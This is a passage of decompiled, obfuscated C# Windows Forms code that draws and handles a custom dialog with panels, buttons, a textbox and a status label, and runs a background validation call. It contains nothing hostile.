				{
					uint num2;
					switch ((num2 = (uint)(num ^ 0x1B30F535)) % 5)
					{
					case 4u:
						break;
					default:
						return;
					case 1u:
						mousePosition = Control.MousePosition;
						num = (int)((num2 * 597835443) ^ 0x69F28A45);
						continue;
					case 2u:
						_2E.Top += mousePosition.Y - _0C.Y;
						_0C = mousePosition;
						num = (int)(num2 * 1322338288) ^ -1055411414;
						continue;
					case 0u:
						_2E.Left += mousePosition.X - _0C.X;
						num = (int)(num2 * 526514288) ^ -220912560;
						continue;
					case 3u:
						return;
					}
					break;
				}
			}
		}

		public void _BB(object P_0, MouseEventArgs P_1)
		{
			_sd = false;
		}

		static Graphics _206C_200C_206E_202A_202C_206F_202A_202D_200B_200B_206E_200E_200B_200E_206E_200C_202D_202C_200E_202B_202D_206F_206F_200E_206B_202D_200C_202E_206C_206E_200D_206D_200B_206F_206E_202C_206E_200B_200F_202E_202E(PaintEventArgs P_0)
		{
			return P_0.Graphics;
		}

		static void _206B_200D_206F_202A_200B_200B_202C_202B_206F_202B_202D_200C_200C_202A_202C_202C_202A_200C_202E_200E_202D_200C_200C_202B_202C_206E_202D_206F_202A_202E_202D_206A_206C_200C_206A_202C_206B_202C_200D_202D_202E(Graphics P_0, SmoothingMode P_1)
		{
			P_0.SmoothingMode = P_1;
		}

		static int _206B_200E_206D_206E_206B_200F_206B_206E_202D_200E_206B_206B_200B_202B_202A_200C_206E_202A_200D_200E_200C_200C_202E_200F_206E_206E_200E_202B_206D_202C_200B_200C_200D_202A_202E_206F_200B_202D_206B_206B_202E(Control P_0)
		{
			return P_0.Width;
		}

		static int _200D_202D_202C_202A_206F_206F_200D_200B_200D_200F_202A_200E_200E_200C_200E_206F_206E_206D_206B_206C_202E_200E_202C_202B_206D_202A_200C_206B_206C_206E_206A_202C_202D_200D_206D_202A_200B_202B_202A_200D_202E(Control P_0)
		{
			return P_0.Height;
		}

		static Region _200F_206F_202B_202E_200C_200F_202D_202B_202E_202C_206E_202E_206D_202E_206C_206B_200F_202C_200D_202A_200C_200D_200B_200E_200F_202C_202C_202D_200F_206C_200F_202C_206B_202A_202C_202C_202A_200B_202E_202E_202E(Graphics P_0)
		{
			return P_0.Clip;
		}

		static void _200B_200D_200D_206F_202A_202B_206A_202E_202E_202E_200E_206E_200C_206F_200F_206C_202C_206E_206E_206C_206A_200B_206A_206A_206F_200C_206B_200E_202C_206C_200E_206D_202A_200C_200B_202E_206B_206D_200E_206F_202E(Graphics P_0, GraphicsPath P_1, CombineMode P_2)
		{
			P_0.SetClip(P_1, P_2);
		}

		static SolidBrush _206D_200E_206C_206D_206C_206C_200F_202C_202A_206F_206E_206C_206D_200D_206D_200F_202A_202C_200E_206D_200B_202C_202B_206E_206B_206C_206C_206B_206D_206F_200C_202B_202C_200D_202B_206F_200D_206E_200E_202A_202E(Color P_0)
		{
			return new SolidBrush(P_0);
		}

		static void _206D_206E_202A_202A_200F_200B_206D_206E_200E_206E_206E_206D_200D_206F_206A_200F_206C_206A_206C_206C_202E_202C_200E_202A_206C_200F_200E_200B_206B_206B_202D_202B_200D_202C_202E_202A_200E_200E_200E_202B_202E(Graphics P_0, Brush P_1, int P_2, int P_3, int P_4, int P_5)
		{
			P_0.FillRectangle(P_1, P_2, P_3, P_4, P_5);
		}

		static void _202C_200F_206C_200B_200E_202E_200C_200C_200E_200B_202D_206E_206B_200E_200F_202C_200B_200E_206D_206C_200D_202B_200D_200D_202B_206F_206A_206D_200C_202D_200C_202C_206C_202B_206B_206C_202D_200C_206D_206E_202E(IDisposable P_0)
		{
			P_0.Dispose();
		}

		static void _200E_200F_206D_200F_206E_206A_206A_206E_206A_206C_202E_202B_202A_206C_206D_202E_206E_202C_206F_202E_206B_202B_200F_202D_206A_206E_202A_200B_200B_202E_202A_202A_206E_206A_200D_200B_202C_206E_206A_206A_202E(Graphics P_0, Region P_1)
		{
			P_0.Clip = P_1;
		}

		static Pen _206F_206C_206A_200F_202B_200B_206C_202A_200E_206A_200F_200E_206D_202A_202B_206F_200F_200C_200C_202C_206E_202B_200B_200F_206D_202E_206E_202E_206D_200E_202A_206B_206F_206A_200C_200E_206F_200F_202C_200C_202E(Color P_0, float P_1)
		{
			return new Pen(P_0, P_1);
		}

		static void _200C_200C_202E_200B_202B_206E_206A_200F_202D_200C_206D_200C_200F_206A_202D_202D_200E_202B_200C_206F_206F_206A_200B_202A_202E_200F_202B_202A_202B_202B_206C_200E_200E_206D_202B_206E_202E_206D_202D_202B_202E(Graphics P_0, Pen P_1, GraphicsPath P_2)
		{
			P_0.DrawPath(P_1, P_2);
		}

		static void _206C_200C_200E_200D_202D_200C_206C_200B_202C_200E_206E_202B_202B_200F_200D_206E_206F_206C_206A_200E_206B_200F_206F_206F_202C_200D_200C_206F_202D_202C_200F_206D_200D_202C_200C_206B_206D_200F_206C_202B_202E(GraphicsPath P_0)
		{
			P_0.Dispose();
		}

		static Keys _202B_200E_202B_206A_202E_200F_206C_202D_200F_206E_200B_206E_200C_202E_202B_206B_200F_206C_200E_200D_202A_200E_202C_200D_206B_206E_206E_206F_200B_200F_200C_206E_206D_200E_206B_200D_206E_206E_202D_200F_202E(KeyEventArgs P_0)
		{
			return P_0.KeyCode;
		}

		static void _206E_202A_206F_206C_202A_202D_206A_202D_202A_206F_206E_206D_200F_206D_202E_206A_200E_200E_202D_202E_202C_206D_206F_200B_206E_200C_206E_200D_200E_202E_206F_202E_206D_202B_206D_206B_200B_206F_202E_202E(Form P_0, DialogResult P_1)
		{
			P_0.DialogResult = P_1;
		}

		static void _206A_202B_200B_202D_200B_202E_202E_200F_202A_202A_206A_206E_202D_202E_200D_206D_202D_202E_206C_206A_200F_206D_202E_200C_206D_200D_200F_200E_206C_202C_200D_206B_200D_202D_200B_206B_200B_206D_206D_206F_202E(Form P_0)
		{
			P_0.Close();
		}

		static MouseButtons _200B_206F_206C_200F_200B_202D_200C_206D_202A_202E_202B_206F_200F_206C_206C_202C_206F_202A_202B_206E_206C_206C_206A_206A_202B_202A_206E_200E_206B_200E_202B_202D_200B_206F_200D_206C_202C_202D_206D_206A_202E(MouseEventArgs P_0)
		{
			return P_0.Button;
		}

		static Point _200F_206B_202C_200B_206F_206D_202D_206F_200D_202B_202C_202D_202C_202E_200B_206A_206F_206E_202A_206E_206D_200E_206E_206B_202A_206E_206D_202D_200D_200B_200E_200F_206D_202E_206F_200C_200F_200B_202E_200F_202E()
		{
			return Control.MousePosition;
		}

		static int _206C_202A_202D_200D_200D_206E_206C_206D_200B_200C_202C_206C_200D_200D_202B_202A_200C_200D_206A_202B_202D_206E_200B_206B_206F_200D_202B_206E_202D_202C_200F_200D_200D_202E_200B_202A_206E_206E_206A_206D_202E(Control P_0)
		{
			return P_0.Left;
		}

		static void _202B_206F_202D_200D_200B_202D_200E_206B_202D_202B_202A_200B_202B_202D_200D_202B_206A_200D_200E_202E_202A_202E_200E_206D_206B_200F_200F_200C_202D_202D_200B_200F_206A_200F_206F_206B_200D_206A_206A_200F_202E(Control P_0, int P_1)
		{
			P_0.Left = P_1;
		}

		static int _202D_206D_206B_206A_206C_200D_202A_200C_206E_206D_200C_202A_206D_200B_200B_200E_206B_206D_206C_206E_200C_202C_200C_200E_202C_202D_206C_200F_200E_200E_202A_202E_202A_202A_202B_206C_200B_206F_206E_202E_202E(Control P_0)
		{
			return P_0.Top;
		}

		static void _206E_206D_206C_200B_206C_206C_206D_206E_206D_206D_200D_200D_200B_200E_206D_206E_202C_200C_206A_202A_202D_200E_202A_202E_200E_200B_206D_200F_206D_202B_200F_200B_202A_202D_202E_202C_200C_202C_206B_206B_202E(Control P_0, int P_1)
		{
			P_0.Top = P_1;
		}
	}

	[CompilerGenerated]
	private sealed class _Fj
	{
		public string _6j;

		public Color _Kb;

		public Color _zG;

		public void _fE(object P_0, PaintEventArgs P_1)
		{
			P_1.Graphics.SmoothingMode = SmoothingMode.AntiAlias;
			SolidBrush solidBrush = new SolidBrush(_Kb);
			while (true)
			{
				int num = -995604197;
				while (true)
				{
					uint num2;
					switch ((num2 = (uint)(num ^ -294719326)) % 4)
					{
					case 2u:
						break;
					default:
						return;
					case 1u:
						P_1.Graphics.FillEllipse(solidBrush, 0, 0, 21, 21);
						num = ((int)num2 * -270685847) ^ 0xC3CA0DC;
						continue;
					case 3u:
						solidBrush.Dispose();
						TextRenderer.DrawText(P_1.Graphics, _6j, _ab, new Rectangle(0, 0, 22, 22), _zG, TextFormatFlags.HorizontalCenter | TextFormatFlags.VerticalCenter);
						num = (int)((num2 * 1621913648) ^ 0x8B2751A);
						continue;
					case 0u:
						return;
					}
					break;
				}
			}
		}

		static Graphics _202C_206D_200C_200C_200E_202C_206B_200C_200D_202B_200D_202A_202B_200B_202C_202C_200C_200B_202C_200B_200E_206C_200D_200F_200C_202B_202D_200C_206A_202B_202A_200C_200F_202E_200C_206A_206E_202D_200F_202C_202E(PaintEventArgs P_0)
		{
			return P_0.Graphics;
		}

		static void _206C_202B_200D_206E_206F_206E_202D_202C_200C_202A_200C_206E_200C_206E_202D_202A_206F_202E_200C_202B_206E_202E_202B_206F_202B_200B_200F_202D_202D_202E_206D_200E_202D_200D_200D_202D_206C_202A_206C_206A_202E(Graphics P_0, SmoothingMode P_1)
		{
			P_0.SmoothingMode = P_1;
		}

		static SolidBrush _206E_202D_200E_200E_206A_202A_200C_200D_206F_202E_202D_200F_202A_206B_202C_200E_206E_200E_206C_202A_202E_206C_200C_206F_206D_202E_202A_202C_200D_200F_200C_202B_200C_206A_206B_200F_206E_206C_206B_202E_202E(Color P_0)
		{
			return new SolidBrush(P_0);
		}

		static void _206F_202C_206A_206B_206C_202B_200F_200C_202B_206D_202C_202C_200C_200C_206E_206C_202D_202C_206E_202D_206C_206D_200E_206F_206E_200D_206B_202D_202A_200C_206C_200C_202B_200B_202D_202D_200F_200C_202E_202A_202E(Graphics P_0, Brush P_1, int P_2, int P_3, int P_4, int P_5)
		{
			P_0.FillEllipse(P_1, P_2, P_3, P_4, P_5);
		}

		static void _206B_200E_206D_200C_206C_202C_202D_202D_206A_206B_206A_200D_206F_200E_200C_206C_200B_206E_206C_202A_206F_206F_202B_206E_202B_202B_200B_202E_206D_200C_206A_200F_202B_206A_206A_202C_200D_206B_200E_206F_202E(Brush P_0)
		{
			P_0.Dispose();
		}

		static void _202B_200E_206C_202A_200D_202D_200C_206F_202B_200E_202D_202C_200B_206A_206B_202C_206A_202D_206F_206F_202D_206E_200F_206D_206A_206B_200C_200B_202C_202C_202E_200D_206B_202B_200F_200D_200F_200B_200C_202E(IDeviceContext P_0, string P_1, Font P_2, Rectangle P_3, Color P_4, TextFormatFlags P_5)
		{
			TextRenderer.DrawText(P_0, P_1, P_2, P_3, P_4, P_5);
		}
	}

	[CompilerGenerated]
	private sealed class _aG
	{
		private sealed class _6H
		{
			public _aG _TA;

			public System.Windows.Forms.Timer _3k;

			public void _Z(object P_0, EventArgs P_1)
			{
				try
				{
					_3k.Stop();
					_3k.Dispose();
				}
				catch
				{
				}
				try
				{
					_TA._3f.DialogResult = DialogResult.OK;
					_TA._3f.Close();
				}
				catch
				{
				}
			}

			static void _202D_200E_202A_200E_202A_206E_206B_200D_206B_200E_206C_200F_206C_202E_206A_206A_206A_202D_200D_202D_200E_200E_202A_202B_202B_206E_206E_200B_200B_206E_202C_206B_202C_202C_202E_202B_206C_200C_200F_200F_202E(System.Windows.Forms.Timer P_0)
			{
				P_0.Stop();
			}

			static void _206C_200E_206F_206C_206C_206C_202B_202E_206B_202E_200F_206C_202A_200C_202B_206D_200D_206F_202C_202A_206C_200C_202E_202B_200D_206E_202A_206C_202B_206E_202A_206C_200F_200E_206A_202D_206B_200E_202D_206E_202E(Component P_0)
			{
				P_0.Dispose();
			}

			static void _206E_206A_200B_202C_206C_206E_202D_202C_206F_206F_202B_206C_206E_200D_200F_206E_200E_202E_206D_206A_200B_206D_202C_200C_206C_206B_202E_206F_200B_206B_200E_200E_200F_206B_202D_200D_206A_202C_206E_206E_202E(Form P_0, DialogResult P_1)
			{
				P_0.DialogResult = P_1;
			}

			static void _202C_202C_200E_200D_202B_206A_206B_202D_206C_206F_202A_200D_206F_200F_202D_202E_200F_206E_200D_206E_200F_202E_202C_200C_206E_206D_202A_200F_200B_200D_202A_200E_206A_206E_202C_202B_206F_202D_200D_200E_202E(Form P_0)
			{
				P_0.Close();
			}
		}

		private sealed class _b
		{
			private sealed class _MA
			{
				public _b _qK;

				public _aG _7k;

				public string _mJ;

				public bool _mL;

				public void _rg()
				{
					_7k._7J(_qK._nK, _mL, _mJ);
				}
			}

			public _aG _6B;

			public string _nK;

			[MethodImpl(MethodImplOptions.NoInlining)]
			public void _t()
			{
				_b _qK = default;
				_aG _7k = default;
				string _mJ;
				bool _mL;
				while (true)
				{
					int num = -620055026;
					while (true)
					{
						uint num2;
						switch ((num2 = (uint)(num ^ -1285773751)) % 4)
						{
						case 0u:
							break;
						case 3u:
							_qK = this;
							num = ((int)num2 * -1750314005) ^ -1692555335;
							continue;
						case 1u:
							_7k = _6B;
							num = (int)(num2 * 996151153) ^ -1187842202;
							continue;
						default:
							_mJ = null;
							_mL = false;
							try
							{
								_mL = _dj._PL(_nK, out _mJ);
							}
							catch (Exception ex)
							{
								while (true)
								{
									IL_0087:
									int num3 = -205754117;
									while (true)
									{
										switch ((num2 = (uint)(num3 ^ -1285773751)) % 3)
										{
										case 0u:
											break;
										case 2u:
											goto IL_00a9;
										default:
											_mJ = _003CModule_003E._200F_206E_206D_206D_202D_200B_200F_200E_202C_200E_206D_202E_200D_202E_202B_206A_200C_200F_200E_202C_202D_206A_200B_200E_202E_206F_206C_200B_200C_206C_206D_202A_202C_200C_206F_202A_206D_206B_206F_202E<string>(-1846892530) + ex.Message;
											goto end_IL_008c;
										}
										goto IL_0087;
										IL_00a9:
										_mL = false;
										num3 = ((int)num2 * -178015524) ^ -1119365698;
										continue;
										end_IL_008c:
										break;
									}
									break;
								}
							}
							try
							{
								_6B._3f.BeginInvoke((Action)(() =>
								{
									_7k._7J(_qK._nK, _mL, _mJ);
								}));
								return;
							}
							catch
							{
								return;
							}
						}
						break;
					}
				}
			}

			static string _202A_206F_206C_206D_202C_200D_202E_200B_202C_206E_202A_202A_202B_200B_202D_206E_200F_206F_206E_206F_202A_206C_206D_202A_200F_200C_202C_200D_206B_206E_206D_200B_200C_200B_200E_206E_200B_206B_206F_206B_202E(Exception P_0)
			{
				return P_0.Message;
			}

			static string _206B_202E_206A_206C_200F_206C_206B_200F_200D_200F_202A_202D_202E_206C_206F_200C_202D_200D_200B_202B_202D_206E_206D_200B_206F_202C_206C_206F_206C_202B_206D_206C_200B_202D_202E_206E_202C_200C_202A_202B_202E(string P_0, string P_1)
			{
				return P_0 + P_1;
			}

			static IAsyncResult _202B_206A_202B_206C_200D_200F_202E_202A_206F_206F_200C_200D_202D_200F_206D_202C_202E_200B_206D_202B_206E_202D_206B_200C_202B_206D_206B_202D_202A_202B_206C_202C_206F_202D_200B_200B_200C_206B_206A_206D_202E(Control P_0, Delegate P_1)
			{
				return P_0.BeginInvoke(P_1);
			}
		}

		private sealed class _Sg
		{
			private sealed class _mk
			{
				public _Sg _PH;

				public _aG _XK;

				public string _yL;

				public bool _BA;

				public void _aC()
				{
					_XK._7J(_PH._sC, _BA, _yL);
				}
			}

			public _aG _lC;

			public string _9j;

			public string _sC;

			[MethodImpl(MethodImplOptions.NoInlining)]
			public void _1h()
			{
				_mk mk = default;
				while (true)
				{
					int num = 1606961644;
					while (true)
					{
						uint num2;
						switch ((num2 = (uint)(num ^ 0x4CAA206E)) % 6)
						{
						case 3u:
							break;
						case 4u:
							mk = new _mk();
							num = (int)(num2 * 1706137376) ^ -311959420;
							continue;
						case 1u:
							mk._yL = null;
							num = (int)(num2 * 1531476241) ^ -414969056;
							continue;
						case 2u:
							mk._XK = _lC;
							num = ((int)num2 * -938442845) ^ 0x295133AD;
							continue;
						case 0u:
							mk._PH = this;
							num = ((int)num2 * -1446285046) ^ 0x54E2038E;
							continue;
						default:
							mk._BA = false;
							try
							{
								mk._BA = _dj._cE(_sC, _9j, out mk._yL);
							}
							catch (Exception ex)
							{
								while (true)
								{
									IL_00b6:
									int num3 = 1221626709;
									while (true)
									{
										switch ((num2 = (uint)(num3 ^ 0x4CAA206E)) % 4)
										{
										case 0u:
											break;
										default:
											goto end_IL_00bb;
										case 3u:
											mk._BA = false;
											num3 = ((int)num2 * -1658298986) ^ 0x4E983996;
											continue;
										case 2u:
											mk._yL = _003CModule_003E._200F_206E_206D_206D_202D_200B_200F_200E_202C_200E_206D_202E_200D_202E_202B_206A_200C_200F_200E_202C_202D_206A_200B_200E_202E_206F_206C_200B_200C_206C_206D_202A_202C_200C_206F_202A_206D_206B_206F_202E<string>(-1846892530) + ex.Message;
											num3 = 1432205695;
											continue;
										case 1u:
											goto end_IL_00bb;
										}
										goto IL_00b6;
										continue;
										end_IL_00bb:
										break;
									}
									break;
								}
							}
							try
							{
								_lC._3f.BeginInvoke(new Action(mk._aC));
								return;
							}
							catch
							{
								return;
							}
						}
						break;
					}
				}
			}

			static string _202A_200C_200F_206D_202C_200B_200D_200E_202B_202D_200B_206A_206A_200F_202E_200C_206D_200C_202D_202E_200F_202D_200F_202A_206A_202C_206F_206D_206A_200C_206D_206F_206C_200F_200B_206C_202D_206D_200B_202D_202E(Exception P_0)
			{
				return P_0.Message;
			}

			static string _206D_200E_200B_202B_206E_200C_206D_202E_200F_200C_200B_206C_206C_200F_202A_200C_206C_206A_200C_200D_206F_200F_200C_206E_206F_200D_206C_206C_202C_206A_202E_202D_202A_202B_200F_200F_202A_200E_206C_206B_202E(string P_0, string P_1)
			{
				return P_0 + P_1;
			}

			static IAsyncResult _206E_200C_200E_206F_200E_206E_200F_200C_202B_200E_200F_206F_200C_202C_200D_202C_202C_200E_206C_202C_202B_202A_206F_206A_202E_202C_206D_200E_202D_202C_202E_202D_206D_200D_206E_206B_206D_202E_202B_206E_202E(Control P_0, Delegate P_1)
			{
				return P_0.BeginInvoke(P_1);
			}
		}

		public int _KF;

		public int _si;

		public Form _3f;

		public Panel _Bk;

		public Button _sl;

		public Panel _Xg;

		public bool _Tm;

		public Panel _Yj;

		public Label _Sf;

		public Panel _rj;

		public bool _k;

		public TextBox _QD;

		public Label _RC;

		public Label _CB;

		public Button _2d;

		public Button _rh;

		public Button _Pe;

		public Button _bK;

		public Label _Le;

		public bool _lc;

		public string _tC;

		public Action<string, Color> _Oi;

		public Action<string, Color, Color> _oB;

		public Action<bool> _II;

		public Action<string, bool, string> _7J;

		public EventHandler _WH;

		public bool _OB;

		public bool _Mh;

		public int _zl;

		public int _8j;

		public string _aF;

		public Panel _q(int P_0, int P_1)
		{
			Panel panel = new Panel();
			while (true)
			{
				int num = -445883648;
				while (true)
				{
					uint num2;
					switch ((num2 = (uint)(num ^ -1534966170)) % 6)
					{
					case 3u:
						break;
					case 4u:
						_3f.Controls.Add(panel);
						num = ((int)num2 * -2024258940) ^ 0x7E60182C;
						continue;
					case 1u:
						panel.BackColor = _Ve;
						num = (int)((num2 * 980340259) ^ 0x4A46B762);
						continue;
					case 5u:
						panel.Region = new Region(_Nd(new Rectangle(0, 0, _si, P_1), 12));
						num = ((int)num2 * -970675054) ^ 0x902016A;
						continue;
					case 2u:
						panel.Location = new Point(_KF, P_0);
						panel.Size = new Size(_si, P_1);
						num = (int)((num2 * 502283717) ^ 0x276E8A35);
						continue;
					default:
						return panel;
					}
					break;
				}
			}
		}

		public void _8L(object P_0, PaintEventArgs P_1)
		{
			P_1.Graphics.SmoothingMode = SmoothingMode.AntiAlias;
			GraphicsPath graphicsPath = _Nd(new Rectangle(0, 0, _Bk.Width - 1, _Bk.Height - 1), 12);
			Pen pen = default;
			while (true)
			{
				int num = 239868274;
				while (true)
				{
					uint num2;
					switch ((num2 = (uint)(num ^ 0x1A1CF724)) % 5)
					{
					case 0u:
						break;
					default:
						return;
					case 3u:
						graphicsPath.Dispose();
						num = (int)((num2 * 524222879) ^ 0x5A7D7F53);
						continue;
					case 2u:
						pen.Dispose();
						num = (int)(num2 * 1443946761) ^ -2049881795;
						continue;
					case 4u:
						pen = new Pen(_ae, 1f);
						P_1.Graphics.DrawPath(pen, graphicsPath);
						num = (int)((num2 * 1319017454) ^ 0x35913D5E);
						continue;
					case 1u:
						return;
					}
					break;
				}
			}
		}

		[MethodImpl(MethodImplOptions.NoInlining)]
		public void _cD(object P_0, EventArgs P_1)
		{
			if (_LB(_aF))
			{
				while (true)
				{
					int num = -150450563;
					while (true)
					{
						uint num2;
						switch ((num2 = (uint)(num ^ -399691774)) % 4)
						{
						case 0u:
							break;
						case 3u:
							_sl.Text = _003CModule_003E._200F_202C_206C_200E_202D_206F_200E_206C_202C_202B_206A_206D_200E_200E_202B_202B_200D_206E_206B_206D_202E_200B_202E_200B_200E_202C_206D_206F_206A_200E_206A_202C_202C_206C_206C_202A_202B_202D_200B_206E_202E<string>(111037902);
							_sl.ForeColor = _4H;
							num = -546984177;
							continue;
						case 1u:
							return;
						default:
							goto end_IL_000d;
						}
						break;
					}
					continue;
					end_IL_000d:
					break;
				}
			}
			_sl.Text = _003CModule_003E._200F_206E_206D_206D_202D_200B_200F_200E_202C_200E_206D_202E_200D_202E_202B_206A_200C_200F_200E_202C_202D_206A_200B_200E_202E_206F_206C_200B_200C_206C_206D_202A_202C_200C_206F_202A_206D_206B_206F_202E<string>(-361092965);
			_sl.ForeColor = _Di;
		}

		public void _wA(object P_0, PaintEventArgs P_1)
		{
			P_1.Graphics.SmoothingMode = SmoothingMode.AntiAlias;
			GraphicsPath graphicsPath = _Nd(new Rectangle(0, 0, _Xg.Width - 1, _Xg.Height - 1), 12);
			if (!_Tm)
			{
				goto IL_003d;
			}
			Color color = _2G;
			goto IL_006f;
			IL_006f:
			Pen pen = new Pen(color, _Tm ? 2f : 1f);
			P_1.Graphics.DrawPath(pen, graphicsPath);
			int num = 741795474;
			goto IL_0042;
			IL_003d:
			num = 1548976304;
			goto IL_0042;
			IL_0042:
			while (true)
			{
				uint num2;
				switch ((num2 = (uint)(num ^ 0x7370834D)) % 4)
				{
				case 0u:
					break;
				default:
					return;
				case 1u:
					goto IL_0063;
				case 3u:
					pen.Dispose();
					graphicsPath.Dispose();
					num = (int)((num2 * 1022656458) ^ 0x57807FF9);
					continue;
				case 2u:
					return;
				}
				break;
			}
			goto IL_003d;
			IL_0063:
			color = _ae;
			goto IL_006f;
		}

		public void _mE(object P_0, PaintEventArgs P_1)
		{
			P_1.Graphics.SmoothingMode = SmoothingMode.AntiAlias;
			GraphicsPath graphicsPath = default;
			while (true)
			{
				int num = -779348763;
				while (true)
				{
					uint num2;
					Color color;
					Pen pen;
					switch ((num2 = (uint)(num ^ -443856773)) % 4)
					{
					case 3u:
						break;
					default:
						return;
					case 2u:
						graphicsPath = _Nd(new Rectangle(0, 0, _rj.Width - 1, _rj.Height - 1), 8);
						if (!_k)
						{
							num = (int)((num2 * 1384197303) ^ 0x2360D8C);
							continue;
						}
						color = _2G;
						goto IL_0080;
					case 1u:
						color = _ae;
						goto IL_0080;
					case 0u:
						return;
						IL_0080:
						pen = new Pen(color, _k ? 2f : 1f);
						P_1.Graphics.DrawPath(pen, graphicsPath);
						pen.Dispose();
						graphicsPath.Dispose();
						num = -853435401;
						continue;
					}
					break;
				}
			}
		}

		public void _UL(object P_0, EventArgs P_1)
		{
			_Tm = true;
			while (true)
			{
				int num = 578008940;
				while (true)
				{
					uint num2;
					switch ((num2 = (uint)(num ^ 0x42BFC8EE)) % 4)
					{
					case 0u:
						break;
					case 2u:
						_k = true;
						num = (int)(num2 * 2067349504) ^ -921190867;
						continue;
					case 3u:
						_Xg.Invalidate();
						num = (int)((num2 * 541797950) ^ 0xB3BCF39);
						continue;
					default:
						_rj.Invalidate();
						return;
					}
					break;
				}
			}
		}

		public void _rH(object P_0, EventArgs P_1)
		{
			_Tm = false;
			_k = false;
			_Xg.Invalidate();
			_rj.Invalidate();
		}

		public void _PI(object P_0, EventArgs P_1)
		{
			try
			{
				_QD.Focus();
			}
			catch
			{
			}
		}

		public void _ve(object P_0, EventArgs P_1)
		{
			try
			{
				_QD.Focus();
			}
			catch
			{
			}
		}

		public void _Lc(object P_0, EventArgs P_1)
		{
			_vH(_3f, _aF);
		}

		public void _qE(string P_0, Color P_1)
		{
			_CB.Text = ((P_0 == null) ? "" : P_0);
			while (true)
			{
				int num = 1537148267;
				while (true)
				{
					uint num2;
					switch ((num2 = (uint)(num ^ 0x20C095A4)) % 4)
					{
					case 0u:
						break;
					default:
						return;
					case 3u:
						_CB.ForeColor = P_1;
						num = (int)(num2 * 1239318707) ^ -7086805;
						continue;
					case 2u:
						_RC.ForeColor = P_1;
						num = ((int)num2 * -656325804) ^ -570944667;
						continue;
					case 1u:
						return;
					}
					break;
				}
			}
		}

		[MethodImpl(MethodImplOptions.NoInlining)]
		public void _WC(string P_0, Color P_1, Color P_2)
		{
			_Sf.Text = ((P_0 == null) ? "" : P_0);
			int num3 = default;
			int num4 = default;
			bool flag = default;
			while (true)
			{
				int num = 614573967;
				while (true)
				{
					uint num2;
					int num6;
					int num5;
					switch ((num2 = (uint)(num ^ 0x1A1561D0)) % 11)
					{
					case 9u:
						break;
					case 10u:
						_Yj.Region = new Region(_Nd(new Rectangle(0, 0, num3, num4), num4 / 2));
						_Sf.Size = new Size(num3, num4);
						num = ((int)num2 * -1298972180) ^ 0x39096132;
						continue;
					case 8u:
						_Yj.Size = new Size(num3, num4);
						num = ((int)num2 * -1677667054) ^ -1635797958;
						continue;
					case 4u:
						if (!flag)
						{
							num = (int)(num2 * 1506263870) ^ -1060193624;
							continue;
						}
						num6 = 38;
						goto IL_013f;
					case 0u:
						num5 = 102;
						goto IL_00e3;
					case 5u:
						_Yj.Location = new Point(_si - num3 - 18, flag ? 5 : 9);
						num = 2029699858;
						continue;
					case 6u:
						_Sf.ForeColor = P_2;
						num = ((int)num2 * -1133925551) ^ 0x15710D9D;
						continue;
					case 3u:
						num6 = 28;
						goto IL_013f;
					case 2u:
						flag = P_0 == _003CModule_003E._206C_206E_206A_206E_206C_202C_206F_206D_202B_202A_200C_206C_200B_206C_202E_200E_202E_202B_206C_206F_200B_200D_202D_200D_206F_200B_200D_206C_206D_206E_202B_206C_206A_200F_202A_200E_206D_206E_202D_200F_202E<string>(-764454756);
						if (flag)
						{
							num5 = 132;
							goto IL_00e3;
						}
						num = 1289706447;
						continue;
					case 1u:
						_Yj.BackColor = P_1;
						num = (int)(num2 * 1850741057) ^ -1424750673;
						continue;
					default:
						{
							_Sf.Font = new Font(_003CModule_003E._202D_200C_206E_202C_200D_200E_206F_200B_202A_206B_202E_206B_206A_200F_206E_206F_202E_200D_206C_206B_200F_200E_206A_202B_200B_206A_206F_206B_200F_206C_200D_206B_202C_200B_206C_206C_202D_202E_200C_200C_202E<string>(-1309552890), flag ? 13f : 9.5f, FontStyle.Bold);
							return;
						}
						IL_013f:
						num4 = num6;
						num = 369437051;
						continue;
						IL_00e3:
						num3 = num5;
						num = 763415112;
						continue;
					}
					break;
				}
			}
		}

		[MethodImpl(MethodImplOptions.NoInlining)]
		public void _0k(bool P_0)
		{
			_lc = P_0;
			try
			{
				_QD.ReadOnly = P_0;
			}
			catch
			{
			}
			try
			{
				_sl.Enabled = !P_0;
			}
			catch
			{
			}
			try
			{
				_2d.Enabled = !P_0;
				_rh.Enabled = !P_0;
			}
			catch
			{
			}
			try
			{
				_bK.Enabled = !P_0;
			}
			catch
			{
			}
			_Pe.Text = (P_0 ? _003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(1911286692) : _003CModule_003E._206C_206E_206A_206E_206C_202C_206F_206D_202B_202A_200C_206C_200B_206C_202E_200E_202E_202B_206C_206F_200B_200D_202D_200D_206F_200B_200D_206C_206D_206E_202B_206C_206A_200F_202A_200E_206D_206E_202D_200F_202E<string>(224106264));
			_XL(_Pe, P_0 || !_dj._Pc(_QD.Text));
		}

		[MethodImpl(MethodImplOptions.NoInlining)]
		public void _KK(string P_0, bool P_1, string P_2)
		{
			if (P_1)
			{
				goto IL_0006;
			}
			goto IL_013a;
			IL_0006:
			int num = 1121460592;
			goto IL_000b;
			IL_000b:
			_6H _6H2 = default;
			string arg = default;
			while (true)
			{
				string text2;
				int num5;
				uint num2;
				switch ((num2 = (uint)(num ^ 0x467BFB40)) % 10)
				{
				case 0u:
					break;
				case 8u:
				{
					int num3;
					int num4;
					if (_dj._Lk)
					{
						num3 = 129741433;
						num4 = num3;
					}
					else
					{
						num3 = 2139792699;
						num4 = num3;
					}
					num = num3 ^ ((int)num2 * -1216705345);
					continue;
				}
				case 6u:
					_tC = P_0;
					num = (int)((num2 * 1950175324) ^ 0x7013834D);
					continue;
				case 1u:
					_XL(_Pe, true);
					_6H2._3k = new System.Windows.Forms.Timer();
					_6H2._3k.Interval = 900;
					_6H2._3k.Tick += _6H2._Z;
					_6H2._3k.Start();
					return;
				case 4u:
					_Pe.Text = _003CModule_003E._202D_200C_206E_202C_200D_200E_206F_200B_202A_206B_202E_206B_206A_200F_206E_206F_202E_200D_206C_206B_200F_200E_206A_202B_200B_206A_206F_206B_200F_206C_200D_206B_202C_200B_206C_206C_202D_202E_200C_200C_202E<string>(490575942);
					num = 59769571;
					continue;
				case 3u:
